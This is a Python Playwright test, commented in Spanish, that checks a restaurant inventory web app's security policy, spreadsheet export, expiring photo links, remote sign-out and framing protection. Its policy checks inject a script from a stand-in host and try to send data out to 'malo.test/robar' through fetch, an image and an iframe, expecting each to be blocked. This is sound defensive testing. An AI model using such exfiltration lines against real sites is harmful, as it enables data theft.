# Política de seguridad de la web (CSP), incrustación, fotos privadas y cerrar en los demás dispositivos.
# Sirve web/ por http, como en producción. Uso: python3 tests/web/prueba_politica.py
import pathlib, os, threading, functools, http.server, io
from playwright.sync_api import sync_playwright
RAIZ=pathlib.Path(__file__).resolve().parents[2]; WEB=RAIZ/'web'; MOCK=open(RAIZ/'tests/web/mock_supabase.js').read()
fallos=[]
def espera(c,msg):
  print(('OK    ' if c else 'FALLA ')+msg)
  if not c: fallos.append(msg)
class H(http.server.SimpleHTTPRequestHandler):
  def log_message(s,*a): pass
  def do_GET(s):   # /otra: una página ajena que intenta incrustar la app
    if s.path!='/otra': return super().do_GET()
    b=f'<iframe src="{BASE}" width=800 height=600></iframe>'.encode();s.send_response(200);s.send_header('content-type','text/html');s.send_header('content-length',str(len(b)));s.end_headers();s.wfile.write(b)
srv=http.server.ThreadingHTTPServer(('127.0.0.1',0),functools.partial(H,directory=str(WEB)));threading.Thread(target=srv.serve_forever,daemon=True).start()
BASE=f'http://127.0.0.1:{srv.server_port}/'
SB='https://ugdarmnwhfpwoawxdqca.supabase.co'
with sync_playwright() as p:
  exe=next((x for x in ['/usr/bin/google-chrome','/usr/bin/chromium'] if os.path.exists(x)),None)
  b=p.chromium.launch(executable_path=exe) if exe else p.chromium.launch()
  cx=b.new_context(service_workers='block',accept_downloads=True);pg=cx.new_page();errs=[];pg.on('pageerror',lambda e:errs.append(str(e)))
  pg.route('**/vendor/supabase.js',lambda r:r.fulfill(body=MOCK,content_type='text/javascript'))
  pg.route('https://malo.test/**',lambda r:r.fulfill(body='window.__pwn=1',content_type='text/javascript',headers={'access-control-allow-origin':'*'}))
  pg.route(SB+'/**',lambda r:r.fulfill(body=b'\x89PNG',content_type='image/png',headers={'access-control-allow-origin':'*'}))
  pg.add_init_script("window.__v=[];document.addEventListener('securitypolicyviolation',e=>__v.push(e.violatedDirective+' '+e.blockedURI))")
  pg.goto(BASE);pg.wait_for_timeout(1300)
  # Recorrido por todas las pestañas: la política no estorba a la app
  pg.evaluate("abrirRestaurante(UI.restaurantes[0]).then(()=>0)");pg.wait_for_timeout(500)
  for m,t in (('pedidos',0),('pedidos',2),('pedidos',5),('pedidos',6),('pedidos',7),('mermas',8),('inventarios',9),('traspasos',10),('bitacora',11),('pedidos',3),('pedidos',4)):
    pg.evaluate(f"UI.modulo='{m}';goTab({t});0");pg.wait_for_timeout(250)
  pg.evaluate("cargarScript('vendor/zxing-browser.min.js').then(()=>0)")
  espera(pg.evaluate("!!window.ZXingBrowser&&XLSX.version==='0.20.3'"),'escáner y lector de Excel nuevo cargan')
  with pg.expect_download() as d: pg.evaluate("(()=>{const w=XLSX.utils.book_new();XLSX.utils.book_append_sheet(w,XLSX.utils.json_to_sheet([{Producto:'=1+1',Cantidad:1.5}]),'H');XLSX.writeFile(w,'x.xlsx')})()")
  import openpyxl; ws=openpyxl.load_workbook(io.BytesIO(pathlib.Path(d.value.path()).read_bytes())).active
  espera(ws['A2'].data_type=='s' and ws['B2'].value==1.5,'se descarga el Excel y un nombre con «=» queda como texto, no como fórmula')
  pg.evaluate("(async()=>{const c=document.createElement('canvas');c.width=c.height=20;const f=await new Promise(r=>c.toBlob(r));const i=new Image();i.src=URL.createObjectURL(f);await i.decode()})()")
  espera(pg.evaluate('__v.length')==0,'la app no choca con la política: '+str(pg.evaluate('__v'))[:300])
  # Lo que bloquea
  pg.evaluate("(()=>{const s=document.createElement('script');s.src='https://malo.test/x.js';document.body.append(s)})()");pg.wait_for_timeout(300)
  espera(not pg.evaluate('window.__pwn===1'),'no carga código de otro sitio')
  espera(pg.evaluate("fetch('https://malo.test/robar',{method:'POST',body:'x'}).then(()=>false,()=>true)"),'no envía datos a otro sitio')
  pg.evaluate("(()=>{new Image().src='https://malo.test/robar?x=1';const f=document.createElement('iframe');f.src='https://malo.test/';document.body.append(f)})()");pg.wait_for_timeout(300)
  v=str(pg.evaluate('__v'));espera('img-src' in v and 'frame-src' in v,'ni con imágenes ni con marcos')
  espera(pg.evaluate(f"fetch('{SB}/rest/v1/x').then(()=>true,()=>false)"),'sí habla con su base')
  # Fotos privadas
  pg.evaluate(f"""(()=>{{window.__f=[];const o=sb.storage.from.bind(sb.storage);sb.storage.from=b=>({{...o(b),createSignedUrl:async(r,s)=>{{__f.push([b,r,s]);return{{data:{{signedUrl:'{SB}/storage/v1/object/sign/mermas/'+r+'?token=t'}}}}}}}});
    const d=document.createElement('div');d.id='zz';d.innerHTML=notaBit({{id:'n',creado:new Date().toISOString(),tipo:'otro',texto:'x',foto_url:'{SB}/storage/v1/object/public/mermas/r1/a.jpg'}});document.body.append(d)}})()""");pg.wait_for_timeout(400)
  espera(pg.evaluate("$('zz').querySelector('img').src.includes('token=t')&&$('zz').querySelector('a').href.includes('token=t')&&__f.length===1&&__f[0][1]==='r1/a.jpg'&&__f[0][2]===3600"),'la foto se pide con un enlace que caduca, una sola vez')
  # Cerrar en los demás
  pg.evaluate("sb.auth.signOut=async o=>{window.__s=o;return{}};cerrarOtras();0");pg.wait_for_timeout(200);pg.click('#dlg-botones >> text=Cerrar en los demás');pg.wait_for_timeout(200)
  espera(pg.evaluate("__s.scope==='others'"),'cierra solo los demás dispositivos')
  espera(not errs,'sin errores: '+'; '.join(errs)[:200])
  # Dentro de otra página: se tapa o se sale del marco
  p2=cx.new_page();p2.route('**/vendor/supabase.js',lambda r:r.fulfill(body=MOCK,content_type='text/javascript'))
  p2.goto('http://localhost:'+str(srv.server_port)+'/otra');p2.wait_for_timeout(1000)
  fr=[f for f in p2.frames if f.url.startswith(BASE)]
  espera(p2.url.startswith(BASE) or (fr and fr[0].evaluate("getComputedStyle(document.documentElement).display")=='none'),'incrustada en otra página no se ve')
  b.close()
print('TODO OK' if not fallos else f'{len(fallos)} fallo(s)');raise SystemExit(1 if fallos else 0)
